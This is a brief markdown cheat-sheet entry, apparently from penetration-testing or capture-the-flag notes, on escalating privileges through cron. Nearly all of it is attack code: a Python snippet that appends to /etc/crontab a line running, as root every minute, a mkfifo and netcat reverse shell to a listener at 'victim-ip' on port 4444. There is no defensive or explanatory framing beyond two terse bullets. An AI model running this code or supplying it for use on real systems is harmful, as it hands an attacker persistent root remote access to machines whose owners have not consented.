## Goal
* TO have cron job to run something as root

## Use python to add cron job
* if os.py can execute as root, then EoP is done
* `shell = '''`
* `* * * * * root rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc victim-ip 4444 >/tmp/f`
* `'''`
* `f = open( '/etc/crontab' , 'a' )`
* `f.write(shell)`
* `f.close()`